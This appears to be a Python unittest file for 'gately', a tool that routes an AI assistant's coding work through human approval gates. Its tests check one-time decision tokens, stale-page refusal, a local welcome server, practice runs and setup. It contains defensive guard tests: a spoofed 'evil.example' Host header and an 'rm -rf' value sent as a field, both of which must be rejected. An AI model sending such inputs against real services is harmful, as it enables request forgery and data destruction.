        self.decision = {"decision": "sendback", "review": {"gately_review": 1, "run": run.id, "step": "approve", "items": [],
                         "notes": [{"text": "Make the heading bigger", "fx": 0.5, "fy": 0.1, "element_text": "Mockup"}], "overall": ""}}
        self.person.answers = [("approve", "")]
        _, outcome = self.engine.approve(run.id)
        title, text = self.person.seen[-1]
        self.assertEqual("Confirm: send it back", title)
        self.assertIn("with 0 changes and 1 note", text, "a pinned note is a note, as the page counts it (QA M4)")
        self.assertIn("sent back to design", outcome)
        brief = __import__("gately.prompts", fromlist=["build"]).build(self.engine, self.engine.status(run.id))
        self.assertIn("Make the heading bigger", brief)

    def test_notes_approved_at_a_gate_reach_the_builder(self):
        run = self.at_gate()
        self.decision = {"decision": "approve", "review": {"gately_review": 1, "run": run.id, "step": "approve", "items": [],
                         "notes": [{"text": "Use the brand blue on the link", "fx": 0.2, "fy": 0.3, "element_text": "Mockup"}], "overall": ""}}
        self.person.answers = [("approve", "")]
        _, outcome = self.engine.approve(run.id)
        self.assertIn("Your 1 note goes along and is made in the next steps", self.person.seen[-1][1])
        self.assertIn("your 1 note goes to the next steps", outcome)
        state = self.run_state(run)
        self.assertNotEqual("waiting", state["status"])
        brief = __import__("gately.prompts", fromlist=["build"]).build(self.engine, self.engine.status(run.id))
        self.assertIn("Use the brand blue on the link", brief)
        page = Path(self.seen_pages[-1]).read_text(encoding="utf-8")
        self.assertIn('"builds_later": true', page)

    def test_located_notes_name_the_direction_and_round(self):
        latest = Engine._located({"text": "Corner text not needed", "frame": "Direction B", "element_text": "Focus", "round": 2}, 2)
        self.assertEqual('Corner text not needed [on Direction B: "Focus"]', latest)
        older = Engine._located({"text": "Digits hard-cut", "frame": "Direction A", "element_text": "24:46", "round": 1}, 2)
        self.assertIn("(earlier round, already handled)", older)

    def test_not_confirmed_leaves_the_gate_waiting(self):
        run = self.at_gate()
        self.decision = {"decision": "approve", "review": {"gately_review": 1, "run": run.id, "step": "approve", "items": [], "notes": [], "overall": ""}}
        self.person.answers = [("cancel", "")]
        _, outcome = self.engine.approve(run.id)
        self.assertIn("not confirmed", outcome)
        self.assertEqual("waiting", self.run_state(run)["status"])

    def post(self, data, step, page):
        import http.client
        conn = http.client.HTTPConnection("127.0.0.1", data["port"], timeout=5)
        body = json.dumps({"gately_review": 1, "run": "r", "step": step, "page": page, "decision": "approve",
                           "items": [], "notes": []})
        conn.request("POST", f"/t/{data['token']}/decision", body=body,
                     headers={"Content-Type": "application/json", "Host": f"127.0.0.1:{data['port']}"})
        status = conn.getresponse().status
        conn.close()
        return status

    def test_server_takes_decisions_and_wait_returns_them(self):
        from gately import live as live_mod
        run = self.at_gate()
        data = live_mod.start(run.dir)
        self.addCleanup(lambda: live_mod.stop(run.dir))
        live_mod.expect(run.dir, "approve", "p1")
        self.assertEqual(200, self.post(data, "approve", "p1"))
        entry = live_mod.wait_decision(run.dir, 3, "approve", "p1")
        self.assertEqual("approve", entry["decision"])
        self.assertEqual(409, self.post(data, "approve", "p1"), "a decision is used once")

    def test_a_click_on_an_older_page_is_refused_and_never_taken(self):
        # re-review N1 and N-b: another gate, an earlier round, or a page with no id gets 409 and is never taken
        from gately import live as live_mod
        run = self.at_gate()
        data = live_mod.start(run.dir)
        self.addCleanup(lambda: live_mod.stop(run.dir))
        live_mod.expect(run.dir, "approve", "now")
        for step, page in (("pick-look", "now"), ("approve", "earlier-round"), ("approve", None)):
            self.assertEqual(409, self.post(data, step, page), (step, page))
        self.assertEqual([], [e for e in live_mod._jsonl(live_mod.folder(run.dir) / "inbox.jsonl") if e["kind"] == "decision"])
        self.assertEqual(200, self.post(data, "approve", "now"))
        self.assertEqual("now", live_mod.wait_decision(run.dir, 3, "approve", "now")["review"]["page"])

    def test_two_waiters_never_take_each_others_click(self):
        # an ask in the background and a gately approve in Terminal: the newer page takes over, the older one stops
        from gately import live as live_mod
        run = self.at_gate()
        data = live_mod.start(run.dir)
        self.addCleanup(lambda: live_mod.stop(run.dir))
        live_mod.expect(run.dir, "approve", "ask-page")
        self.assertEqual(200, self.post(data, "approve", "ask-page"))  # clicked just before the second page opened
        live_mod.expect(run.dir, "approve", "terminal-page")
        self.assertEqual(409, self.post(data, "approve", "ask-page"), "the older page now says it is out of date")
        self.assertEqual("ask-page", live_mod.wait_decision(run.dir, 1, "approve", "ask-page")["review"]["page"],
                         "a click taken in before the change is not lost")
        self.assertIn("newer gately page", live_mod.wait_decision(run.dir, 1, "approve", "ask-page")["error"])
        self.assertEqual(200, self.post(data, "approve", "terminal-page"))
        self.assertEqual("terminal-page", live_mod.wait_decision(run.dir, 3, "approve", "terminal-page")["review"]["page"])

    def test_an_interrupted_waiter_leaves_no_expectation(self):
        # re-review 3, item 4: Ctrl-C while it waits, or a failure before it waits
        from gately import live as live_mod
        run = self.at_gate()
        expected = live_mod.folder(run.dir) / "expect.json"
        live_mod.expect(run.dir, "approve", "p")
        with mock.patch("gately.live.time.sleep", side_effect=KeyboardInterrupt), self.assertRaises(KeyboardInterrupt):
            live_mod.wait_decision(run.dir, 5, "approve", "p")
        self.assertFalse(expected.exists())
        with mock.patch("gately.engine.live.start", return_value={"port": 5, "token": "tok"}), \
                mock.patch.object(Engine, "_show", side_effect=OSError("no browser")), self.assertRaises(OSError):
            Engine(self.repo)._browser_decision(run.id)
        self.assertFalse(expected.exists())

    def test_the_live_page_does_not_count_a_choice_as_waiting(self):
        from gately import live as live_mod
        run = self.at_gate()
        live_mod._append(run.dir, "inbox.jsonl", {"id": "d1", "kind": "decision", "at": "x", "text": "",
                                                  "decision": "approve", "review": {"step": "approve", "page": "p"}})
        live_mod._append(run.dir, "inbox.jsonl", {"id": "n1", "kind": "note", "at": "x", "text": "bigger"})
        self.assertEqual(["note"], [e["kind"] for e in live_mod.state(run.dir)["inbox"]])

    def test_an_out_of_date_page_says_so_and_unlocks(self):
        js = review.PANEL_JS
        self.assertIn("if(r.status===409){lock(false);box.textContent='This page is out of date", js)
        self.assertIn("Use the newest gately page", js)

    def test_a_choice_made_for_another_step_is_not_taken(self):
        run = self.at_gate()
        engine = Engine(self.repo, confirmer=self.person, browser=lambda r, s, p: {
            "decision": "approve", "review": {"gately_review": 1, "run": run.id, "step": "pick-look", "items": [],
                                              "notes": [], "overall": ""}})
        _, outcome = engine.approve(run.id)
        self.assertIn("another step", outcome)
        self.assertEqual([], self.person.seen, "no window asks about it")
        self.assertEqual("waiting", self.run_state(run)["status"])

    def test_the_page_knows_its_id_and_its_buttons_work_once(self):
        run = self.at_gate()
        seen = []
        engine = Engine(self.repo, confirmer=self.person, browser=lambda r, s, p: seen.append(Path(p).read_text(encoding="utf-8")) or None)
        with mock.patch("gately.engine.secrets.token_hex", return_value="feedfacecafebeef"):
            engine.approve(run.id)
        self.assertIn('"page": "feedfacecafebeef"', seen[0])
        for words in ("page:S.page", "if(sent)return", "lock(true)", "o.disabled=sent||"):
            self.assertIn(words, review.PANEL_JS)

    def test_the_confirm_window_names_the_step(self):
        run = self.at_gate()
        engine = Engine(self.repo, confirmer=self.person, browser=lambda r, s, p: {
            "decision": "approve", "review": {"gately_review": 1, "run": run.id, "step": "approve", "items": [],
                                              "notes": [], "overall": ""}})
        self.person.answers = [("cancel", "")]
        engine.approve(run.id)
        gate = next(st for st in self.run_state(run)["workflow"]["steps"] if st["id"] == "approve")
        self.assertTrue(self.person.seen[-1][1].startswith(f"Step: {gate.get('title') or 'approve'}\n"), self.person.seen[-1][1])

    def test_mockup_page_has_the_glance_in_its_panel(self):
        run = self.at_gate()
        page = Path(self.engine.review(run.id)).read_text(encoding="utf-8")
        self.assertIn("At a glance", page)
        self.assertIn("Files it may change", page)
        self.assertIn("When you approve", page)


class WelcomeServer(Base):
    def setUp(self):
        super().setUp()
        from gately import live as live_mod
        self.live = live_mod
        patcher = mock.patch.dict(os.environ, {"GATELY_PROJECTS_DIR": str(Path(self.tmp.name) / "Projects"),
                                               "GIT_CONFIG_GLOBAL": "/dev/null"})
        patcher.start()
        self.addCleanup(patcher.stop)
        self.data = live_mod.start_welcome()
        self.addCleanup(live_mod.stop_welcome)

    def test_welcome_is_local_and_guarded(self):
        self.assertTrue(self.live.welcome_url(self.data).startswith("http://127.0.0.1:"))
        status, headers, body = self.request("GET", "")
        self.assertEqual(200, status)
        self.assertIn("default-src 'none'", headers["Content-Security-Policy"])
        self.assertEqual(404, self.request("GET", "", token="wrong")[0])
        self.assertEqual(404, self.request("GET", "", host=f"evil.example:{self.data['port']}")[0])
        self.assertEqual(400, self.request("POST", "answers", body=b'{"making":"web"}', kind="text/plain")[0])
        self.assertEqual(404, self.request("POST", "approve", body=b"{}")[0], "the first visit cannot approve")

    def test_answers_round_trip(self):
        self.assertEqual(200, self.request("POST", "answers", body=b'{"making": "web"}')[0])
        self.assertEqual("web", json.loads(self.request("GET", "state")[2])["profile"]["making"])

    def test_a_new_project_from_the_page(self):
        status, _, body = self.request("POST", "project", body=b'{"name": "Tip App"}')
        self.assertEqual(200, status)
        self.assertEqual(("Projects", "tip-app"), Path(json.loads(body)["path"]).parts[-2:])
        status, _, body = self.request("POST", "project", body=b'{"name": "tip app"}')
        self.assertEqual(400, status)
        self.assertIn("already has files", json.loads(body)["error"])

    def test_the_guides_are_served_with_the_first_visit(self):
        self.assertEqual(200, self.request("GET", "guides")[0])
        self.assertTrue(json.loads(self.request("GET", "state")[2])["guides"])

    def post_answers(self, body):
        return json.loads(self.request("POST", "answers", body=json.dumps(body).encode())[2])

    def test_the_design_answer_sets_the_preset(self):
        self.post_answers({"design": "plain"})
        self.assertEqual("plain", taste.settings()["preset"])

    def test_the_liked_site_is_added_once_when_they_continue(self):
        self.post_answers({"design_like": "lin"})
        self.assertEqual([], taste.load()["Inspirations"], "nothing is added while they type")
        self.post_answers({"design_like": "linear.app, calm layout", "final": True})
        self.post_answers({"design_like": "stripe.com, the type", "final": True})
        texts = [e["text"] for e in taste.load()["Inspirations"]]
        self.assertEqual(1, len(texts))
        self.assertIn("stripe.com, the type", texts[0])

    def test_hand_edits_to_taste_are_kept(self):
        self.post_answers({"design": "plain"})
        taste.set_level("emoji", "warn")
        state = self.post_answers({"design": "default"})
        self.assertEqual("plain", taste.settings()["preset"])
        self.assertIn("kept", state["taste_note"])

    def post_taste(self, body):
        status, _, raw = self.request("POST", "taste", body=json.dumps(body).encode())
        return status, json.loads(raw)

    def test_taste_page_round_trip(self):
        self.assertEqual(200, self.request("GET", "taste")[0])
        state = json.loads(self.request("GET", "taste/state")[2])
        self.assertEqual({"default", "plain"}, set(state["presets"]))
        self.assertIn("em dash", state["rules_help"])
        status, body = self.post_taste({"rule": "emoji", "level": "warn"})
        self.assertEqual("warn", body["settings"]["rules"]["emoji"])
        self.assertEqual(400, self.post_taste({"rule": "emoji", "level": "loud"})[0])
        self.assertEqual(400, self.post_taste({"rm": "-rf"})[0])

    def test_taste_page_edits_every_part(self):
        self.assertEqual("plain", self.post_taste({"preset": "plain"})[1]["settings"]["preset"])
        self.assertIn("Huge blobs", self.post_taste({"verdict_add": "Huge blobs"})[1]["settings"]["verdicts"])
        self.assertEqual([], self.post_taste({"verdict_remove": 0})[1]["settings"]["verdicts"])
        body = self.post_taste({"add": "like", "text": "One strong accent colour"})[1]
        self.assertTrue(any("One strong accent" in e["text"] for e in body["taste"]["Likes"]))
        self.assertEqual([], self.post_taste({"remove": "like", "index": 0})[1]["taste"]["Likes"])
        taste.add("dislike", "Tiny grey text", proposed=True)
        body = self.post_taste({"confirm": [0]})[1]
        self.assertTrue(any("Tiny grey" in e["text"] for e in body["taste"]["Dislikes"]))

    def test_taste_page_copy_is_plain(self):
        page = self.request("GET", "taste")[2].decode()
        self.assertNotRegex(page, r"\b\d+ of \d+\b")
        self.assertNotIn("\u2014", page)
        self.assertIn("Your taste", page)

    def test_a_short_liked_site_does_not_block_the_first_visit(self):
        self.post_answers({"design_like": "linear.app, calm layout", "final": True})
        status, _, _ = self.request("POST", "answers", body=json.dumps({"design_like": "Arc", "final": True}).encode())
        self.assertEqual(200, status)
        texts = [e["text"] for e in taste.load()["Inspirations"]]
        self.assertEqual(1, len(texts))
        self.assertIn("Arc", texts[0])

    def test_a_second_start_reuses_the_server(self):
        self.assertEqual(self.data["port"], self.live.start_welcome()["port"])

    def test_the_page_has_every_screen_in_plain_copy(self):
        page = self.request("GET", "")[2].decode()
        for screen in welcome.SCREENS:
            self.assertIn(f'data-screen="{screen}"', page)
        self.assertNotRegex(page, r"\b\d+ of \d+\b")
        self.assertNotIn("\u2014", page)
        self.assertNotIn("/*FONTS*/", page)

    def test_the_app_screens_say_window_and_pass_the_default_taste(self):
        page = self.request("GET", "")[2].decode()
        self.assertIn('h1[tabindex="-1"]:focus{outline:none}', page, "no browser ring on the headline")
        self.assertIn("another window", page)
        self.assertNotIn("another tab", page)
        css = page[page.index("<style>"):page.index("</style>")]
        self.assertNotRegex(css, r"letter-spacing:\s*[^-\s]", "no tracked text")
        import re
        self.assertEqual({"h1"}, {sel.strip() for sel in re.findall(r"([^{}]+)\{[^}]*letter-spacing", css)},
                         "only the big title is drawn tighter")
        self.assertNotIn("text-transform", css)
        self.assertNotRegex(css, r"\.say code\{[^}]*monospace", "sentences people type are not set in monospace")
        for rule, help_text in designlint.RULE_HELP.items():
            self.assertIn(rule, designlint.RULES)
            self.assertGreater(len(help_text.split()), 6, rule + " says what it looks like")
        taste_page = self.request("GET", "taste")[2].decode()
        self.assertNotIn("text-transform", taste_page)
        self.assertNotIn("Nothing yet.<", taste_page)


class Practice(Base):
    def setUp(self):
        super().setUp()
        patcher = mock.patch.dict(os.environ, {"GATELY_PRACTICE_DIR": str(Path(self.tmp.name) / "gately-practice"),
                                               "GIT_CONFIG_GLOBAL": "/dev/null"})
        patcher.start()
        self.addCleanup(patcher.stop)

    def test_practice_folder_is_made_and_never_takes_someone_elses(self):
        p = practice.create()
        self.assertTrue((p / practice.MARKER).is_file())
        self.assertEqual(p, practice.create(), "making it again resets gately's own folder")
        system.remove_tree(p)
        p.mkdir()
        (p / "mine.txt").write_text("x", encoding="utf-8")
        with self.assertRaisesRegex(GatelyError, "is not gately's practice folder"):
            practice.create()
        self.assertTrue((p / "mine.txt").is_file())

    def test_the_bug_is_real_and_the_check_sees_it(self):
        p = practice.create()
        self.assertNotEqual(0, subprocess.run([sys.executable, "-B", "check_tips.py"], cwd=p, capture_output=True).returncode)
        (p / "tips.py").write_text("def total(bill, percent):\n    return round(bill * (1 + percent / 100), 2)\n", encoding="utf-8")
        self.assertEqual(0, subprocess.run([sys.executable, "-B", "check_tips.py"], cwd=p, capture_output=True).returncode)

    def test_the_shipped_page_is_what_build_makes(self):
        p = practice.create()
        shipped = (p / "index.html").read_text(encoding="utf-8")
        subprocess.run([sys.executable, "-B", "build.py"], cwd=p, check=True, capture_output=True)
        self.assertEqual(shipped, (p / "index.html").read_text(encoding="utf-8"))
        self.assertIn("$70.00", shipped, "the bug shows on the page")

    def test_no_practice_yet(self):
        self.assertEqual("not started", practice.status()["state"])

    def test_every_practice_brief_asks_the_ai_to_explain_the_step(self):
        run, text = practice.start(lambda cwd: Engine(cwd, confirmer=self.person))
        self.assertIn(f"gately prompt {run.id}", text)
        engine = Engine(practice.folder())
        self.assertIn("tell them in one or two plain sentences", prompts.build(engine, engine.status(run.id)))
        self.assertEqual("running", practice.status()["state"])

    def test_practice_run_reaches_delivered_with_the_person_approving(self):
        run, _ = practice.start(lambda cwd: Engine(cwd, confirmer=self.person))
        folder = practice.folder()
        engine = Engine(folder, confirmer=self.person)

        def fill(step, text):
            r = Run(engine.project, run.id)
            r.load()
            (run.artifacts / r.state["steps"][step]["report"]).write_text(text, encoding="utf-8")

        fill("requirement", report(["Goal", "Scope", "Out of scope", "Acceptance criteria", "States and transitions", "Open questions"],
                                   {"Acceptance criteria": "- AC1: a $50 bill with a 20% tip totals $60.00"}))
        engine.submit(run.id)
        fill("design", report(["Approach", "Files to change", "Risks", "Rollback", "How it will be checked"]))
        (run.artifacts / "plan.json").write_text(json.dumps({
            "tasks": [{"id": "t1", "outcome": "the tip is a percent of the bill", "paths": ["tips.py", "index.html"]}],
            "allowed_paths": ["tips.py", "index.html"],
            "checks": [{"id": "tips", "argv": [sys.executable, "-B", "check_tips.py"], "required": True, "criteria": ["AC1"]}]}), encoding="utf-8")
        engine.submit(run.id)
        self.assertEqual("waiting", practice.status()["state"])
        engine.approve(run.id)
        (folder / "tips.py").write_text("def total(bill, percent):\n    return round(bill * (1 + percent / 100), 2)\n", encoding="utf-8")
        subprocess.run([sys.executable, "-B", "build.py"], cwd=folder, check=True, capture_output=True)
        fill("implement", report(["What changed", "How I checked it", "Left out or unsure"]))
        engine.submit(run.id)
        fill("review", report(["Scope reviewed", "States checked", "Tests read", "Findings", "Verdict"],
                              {"Findings": "- [note] tips.py:2 - fine", "Verdict": "pass, it is correct"}))
        engine.submit(run.id, reviewer="claude-subagent-1")
        engine.run_checks(run.id)
        fill("summary", report(["Delivered", "Checks", "Limitations", "Follow-ups"]))
        _, outcome = engine.submit(run.id)
        self.assertEqual("delivered", outcome)
        s = practice.status()
        self.assertEqual("delivered", s["state"])
        self.assertEqual([("tips", "pass")], [(c["id"], c["status"]) for c in s["checks"]])
        self.assertIn("tips.py", s["changed"])
        self.assertEqual(["the tip is a percent of the bill"], s["plan"])
        self.assertEqual("practice/index.html", s["page"])


class AskOwner(Base):
    def test_ask_refuses_when_nothing_is_waiting(self):
        run = self.to_implement()
        with self.assertRaisesRegex(GatelyError, "nothing is waiting"):
            self.engine.ask(run.id)

    def test_ask_closes_its_copy_of_the_log(self):
        run = self.at_gate()
        with mock.patch("gately.engine.subprocess.Popen") as popen, \
                mock.patch("gately.engine.gates.window_available", return_value=True):
            popen.return_value.pid = os.getpid()
            self.engine.ask(run.id)
        self.assertTrue(popen.call_args.kwargs["stdout"].closed)

    def test_ask_starts_one_background_approval(self):
        run = self.at_gate()
        with mock.patch("gately.engine.subprocess.Popen") as popen, \
                mock.patch("gately.engine.gates.window_available", return_value=True):
            popen.return_value.pid = os.getpid()
            _, text = self.engine.ask(run.id)
            self.assertIn(f"--run={run.id}", popen.call_args[0][0])
            self.assertIn("Waiting for you", text)
            _, again = self.engine.ask(run.id)
            self.assertEqual(1, popen.call_count)
            self.assertIn("Already waiting", again)

    def test_an_old_ask_is_not_still_waiting(self):
        # After a restart the ask's process id can belong to another program.
        run = self.at_gate()
        step = self.engine._step(run)["id"]
        (run.dir / "ask.json").write_text(json.dumps({"pid": os.getpid(), "step": step,
                                                      "started_ts": time.time() - 3 * 3600}), encoding="utf-8")
        self.assertEqual("no decision", self.engine.ask_wait(run.id, timeout=0)[0])
        with mock.patch("gately.engine.subprocess.Popen") as popen, \
                mock.patch("gately.engine.gates.window_available", return_value=True):
            popen.return_value.pid = os.getpid()
            self.assertIn("Waiting for you", self.engine.ask(run.id)[1])
        self.assertLess(time.time() - json.loads((run.dir / "ask.json").read_text(encoding="utf-8"))["started_ts"], 60)

    def test_ask_on_a_computer_without_the_window_points_to_the_terminal(self):
        run = self.at_gate()
        with mock.patch("gately.engine.gates.window_available", return_value=False):
            with self.assertRaisesRegex(GatelyError, "approves in a Terminal"):
                self.engine.ask(run.id)
        with mock.patch("gately.engine.gates.method", return_value="none"):
            with self.assertRaisesRegex(GatelyError, "Tcl/Tk"):
                self.engine.ask(run.id)

    def test_ask_wait_reports_the_decision_or_keeps_waiting(self):
        run = self.at_gate()
        (run.dir / "ask.json").write_text(json.dumps({"pid": os.getpid(), "step": "approve"}), encoding="utf-8")
        self.assertEqual("waiting", self.engine.ask_wait(run.id, 1)[0])
        (run.dir / "ask-result.json").write_text(json.dumps({"outcome": "approved", "step": "approve", "text": "approved"}), encoding="utf-8")
        self.assertEqual("approved", self.engine.ask_wait(run.id, 1)[0])

    def test_the_background_approval_records_what_the_person_decided(self):
        run = self.at_gate()
        decision = {"decision": "approve", "review": {"gately_review": 1, "run": run.id, "step": "approve", "items": [],
                                                     "notes": [], "overall": ""}}
        engine = Engine(self.repo, confirmer=self.person, browser=lambda r, s, p: decision)
        engine._ask_child(run.id)
        self.assertEqual("approved", json.loads((run.dir / "ask-result.json").read_text(encoding="utf-8"))["outcome"])
        self.assertNotEqual("waiting", self.run_state(run)["status"])

    def test_a_send_back_is_reported_as_sent_back(self):
        run = self.at_gate()
        decision = {"decision": "sendback", "review": {"gately_review": 1, "run": run.id, "step": "approve", "items": [],
                                                      "notes": [{"text": "Use a docstring"}], "overall": ""}}
        engine = Engine(self.repo, confirmer=self.person, browser=lambda r, s, p: decision)
        engine._ask_child(run.id)
        self.assertEqual("sent back", json.loads((run.dir / "ask-result.json").read_text(encoding="utf-8"))["outcome"])

    def mac(self):
        popen = mock.patch("gately.engine.subprocess.Popen")
        stack = [popen, mock.patch("gately.engine.gates.window_available", return_value=True)]
        started = [p.start() for p in stack]
        for p in stack:
            self.addCleanup(p.stop)
        started[0].return_value.pid = os.getpid()
        return started[0]

    def test_a_closed_approval_tab_can_be_opened_again(self):
        run = self.at_gate()
        self.mac()
        self.engine.ask(run.id)
        data = json.loads((run.dir / "ask.json").read_text(encoding="utf-8"))
        data["link"] = "http://127.0.0.1:5/t/tok/files/review-approve.html"
        (run.dir / "ask.json").write_text(json.dumps(data), encoding="utf-8")
        with mock.patch.object(Engine, "_open_url") as opened:
            _, text = self.engine.ask(run.id)
        self.assertIn("http://127.0.0.1:5/t/tok/files/review-approve.html", text)
        opened.assert_called_once_with("http://127.0.0.1:5/t/tok/files/review-approve.html")

    def test_the_browser_approval_records_its_link_for_ask(self):
        run = self.at_gate()
        (run.dir / "ask.json").write_text(json.dumps({"pid": os.getpid(), "step": "approve"}), encoding="utf-8")
        with mock.patch("gately.engine.live.start", return_value={"port": 5, "token": "tok"}), \
                mock.patch("gately.engine.live.wait_decision", return_value=None), \
                mock.patch("gately.engine.live.stop"), mock.patch.object(Engine, "_open_url"):
            Engine(self.repo)._browser_decision(run.id)
        self.assertIn("/t/tok/files/review-approve.html", json.loads((run.dir / "ask.json").read_text(encoding="utf-8"))["link"])

    def test_ask_also_opens_the_one_more_round_question_of_a_stopped_run(self):
        run = self.at_gate()
        r = Run(self.engine.project, run.id)
        r.load()
        r.state["status"] = "stopped"
        r.save()
        popen = self.mac()
        _, text = self.engine.ask(run.id)
        self.assertEqual(1, popen.call_count)
        self.assertIn("ask", Engine.next_action(self.run_state(run)))

    def test_after_cancel_the_ai_is_told_to_ask_again_not_to_approve(self):
        run = self.at_gate()
        (run.dir / "ask.json").write_text(json.dumps({"pid": os.getpid(), "step": "approve"}), encoding="utf-8")
        (run.dir / "ask-result.json").write_text(json.dumps({"outcome": "not confirmed", "step": "approve",
                                                            "text": "not confirmed; decide again on the page and run gately approve again"}), encoding="utf-8")
        outcome, text = self.engine.ask_wait(run.id, 1)
        self.assertEqual("not confirmed", outcome)
        self.assertIn(f"gately ask {run.id}", text)
        self.assertNotIn("gately approve", text)

    def test_skill_lets_the_owners_request_start_a_run(self):
        # re-review N6: the main path ("Use gately to ...") must not make the AI ask again
        text = (ROOT / "gately" / "data" / "skill" / "SKILL.md").read_text(encoding="utf-8")
        self.assertIn("that request is their yes to a new run", text)
        self.assertNotIn("Never start a new run without asking", text)

    def test_skill_knows_the_guides(self):
        self.assertIn("open gately's guides, run `gately guide`", (ROOT / "gately" / "data" / "skill" / "SKILL.md").read_text(encoding="utf-8"))

    def test_skill_knows_the_taste_page(self):
        self.assertIn("open their taste, run `gately taste`", (ROOT / "gately" / "data" / "skill" / "SKILL.md").read_text(encoding="utf-8"))

    def test_skill_knows_the_practice_run_and_the_welcome_page(self):
        text = (ROOT / "gately" / "data" / "skill" / "SKILL.md").read_text(encoding="utf-8")
        self.assertIn("gately practice", text)
        self.assertIn("gately welcome", text)
        self.assertIn("not confirmed", text)

    def test_skill_says_ask_and_never_press(self):
        text = (ROOT / "gately" / "data" / "skill" / "SKILL.md").read_text(encoding="utf-8")
        self.assertIn("gately ask", text)
        self.assertIn("Only you press Approve", text)
        self.assertNotRegex(text, r"\bhe\b")


class Setup(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.home = Path(self.tmp.name) / "home"
        self.home.mkdir()
        patcher = mock.patch.dict(os.environ, {"HOME": str(self.home), "USERPROFILE": str(self.home),
                                               "GATELY_HOME": str(self.home / ".gately")})
        patcher.start()
        self.addCleanup(patcher.stop)

    def setup_ok(self, path_env="/usr/bin"):
        return install.setup(start_welcome=lambda: {"port": 1, "token": "t"}, open_url=lambda url: None,
                             profile=self.home / ".zprofile", path_env=path_env, user_path=lambda folder: None)

    def test_windows_gets_launchers_and_a_copied_skill(self):
        with mock.patch("gately.install.sys.platform", "win32"):
            install.install()
        local_bin = self.home / ".local" / "bin"
        cmd = (local_bin / "gately.cmd").read_text(encoding="utf-8")
        for part in ("gately launcher", sys.executable, "gately_main.py", "%*"):
            self.assertIn(part, cmd)
        self.assertIn('"$@"', (local_bin / "gately").read_text(encoding="utf-8"))
        claude = self.home / ".claude" / "skills" / "gately"
        self.assertFalse(claude.is_symlink())
        self.assertTrue((claude / "SKILL.md").is_file())

    def test_someone_elses_launcher_is_left_alone(self):
        local_bin = self.home / ".local" / "bin"
        local_bin.mkdir(parents=True)
        (local_bin / "gately.cmd").write_text("@echo something else\n", encoding="utf-8")
        with mock.patch("gately.install.sys.platform", "win32"):
            out = install.install()
        self.assertEqual("@echo something else\n", (local_bin / "gately.cmd").read_text(encoding="utf-8"))
        self.assertIn("skip", out)

    def test_the_windows_path_gets_the_folder_once(self):
        folder = r"C:\u\.local\bin"
        self.assertEqual(r"C:\a;C:\u\.local\bin", install.add_to_windows_path(folder, r"C:\a"))
        self.assertEqual(folder, install.add_to_windows_path(folder, ""))
        self.assertIsNone(install.add_to_windows_path(folder, "C:\\a;c:\\U\\.local\\bin\\"))

    def test_each_system_has_its_profile_and_command(self):
        for name, profile, command in (("darwin", ".zprofile", "gately"), ("linux", ".profile", "gately"),
                                       ("win32", None, "gately.cmd")):
            with mock.patch("gately.install.sys.platform", name):
                self.assertEqual(self.home / profile if profile else None, install.profile_file())
                self.assertEqual(command, install.command_path().name)
        with mock.patch("gately.install.sys.platform", "win32"):
            self.assertIn("/.local/bin/gately.cmd", install.skill_text())

    def test_windows_setup_adds_the_folder_to_the_user_path(self):
        added = []
        with mock.patch("gately.install.sys.platform", "win32"):
            out = install.setup(start_welcome=lambda: {"port": 1, "token": "t"}, open_url=lambda url: None,
                                path_env="", user_path=added.append)
        self.assertEqual([str(self.home / ".local" / "bin")], added)
        self.assertIn("gately.cmd", out)
        # Codex's config.toml and Git Bash both need / (a \\U in TOML stops Codex starting)
        self.assertIn(f'"{self.home.as_posix()}/.gately"', out)
        self.assertIn(f"`{(self.home / '.local' / 'bin' / 'gately.cmd').as_posix()} practice`", out)

    def test_setup_does_not_need_git(self):
        with mock.patch.object(gitscope, "git_usable", return_value=False):
            out = self.setup_ok()
        self.assertIn("http://127.0.0.1:1/t/t/", out)
        self.assertTrue((self.home / ".claude" / "skills" / "gately").exists())

    def test_setup_installs_opens_the_welcome_and_tells_the_chat_what_next(self):
        out = self.setup_ok()
        self.assertIn("http://127.0.0.1:1/t/t/", out)
        self.assertIn(" ask ", out)
        self.assertIn(" practice", out)
        self.assertIn("Never press anything", out)
        self.assertIn("writable_roots", out, "the Codex setting from the AI apps note")
        self.assertTrue((self.home / ".claude" / "skills" / "gately").exists())

    def test_the_codex_setting_is_merged_not_duplicated(self):
        self.assertIn("already has a [sandbox_workspace_write] section", self.setup_ok())

    def test_setup_still_says_what_next_when_the_welcome_page_fails(self):
        def broken():
            raise GatelyError("the welcome page did not start")
        out = install.setup(start_welcome=broken, open_url=lambda url: None,
                            profile=self.home / ".zprofile", path_env="/usr/bin", user_path=lambda folder: None)
        self.assertIn("did not open", out)
        self.assertIn("writable_roots", out)
        self.assertIn(" practice", out)

    def test_setup_offers_unslop_until_it_is_added(self):
        with mock.patch.object(profile, "detect_ai", return_value=["claude"]):
            self.assertIn("unslop", self.setup_ok())
            both = {"claude": True, "codex": True}
            with mock.patch.object(references, "unslop_added", return_value=both), \
                    mock.patch.object(references, "configured", return_value=both):
                out = self.setup_ok()
        self.assertNotIn("unslop", out)
        self.assertNotIn("Shall I add", out)
        with mock.patch.object(profile, "detect_ai", return_value=["claude"]), \
                mock.patch.object(references, "configured", return_value=both), \
                mock.patch.object(references, "unslop_added", return_value={"claude": False, "codex": False}):
            update = self.setup_ok()
        self.assertIn("unslop", update)
        self.assertIn("Shall I add it?", update)
        self.assertNotIn("claude mcp add", update)

    @unittest.skipIf(sys.platform == "win32", "Windows adds to the user PATH instead; see the user PATH tests")
    def test_setup_adds_the_path_line_once_and_only_when_needed(self):
        self.setup_ok()
        self.setup_ok()
        self.assertEqual(1, (self.home / ".zprofile").read_text(encoding="utf-8").count("added by gately setup"))
        (self.home / ".zprofile").unlink()
        self.setup_ok(path_env=f"{self.home}/.local/bin:/usr/bin")
        self.assertFalse((self.home / ".zprofile").exists())


class BeginnerHelp(Base):
    def test_beginners_get_plain_explanations_and_others_do_not(self):
        run = self.engine.start("standard", "Fix add so two plus three is five")
        profile.save({"experience": "none"})
        self.assertIn("## The owner is new to this", prompts.build(self.engine, self.engine.status(run.id)))
        profile.save({"experience": "fair"})
        self.assertNotIn("## The owner is new to this", prompts.build(self.engine, self.engine.status(run.id)))


class ApprovalPage(Base):
    REQUIREMENT = {
        "Goal": ("Close the small findings left by the last review (run `fix-2ab3`, commit `4d5e6f7`), so the walkthrough "
                 "is sturdy.\n\n- A screen reader user hears the verdict."),
        "Out of scope": "- The footer's contact links (`src/pages/footer.html`).\n- Anything not named in Scope.",
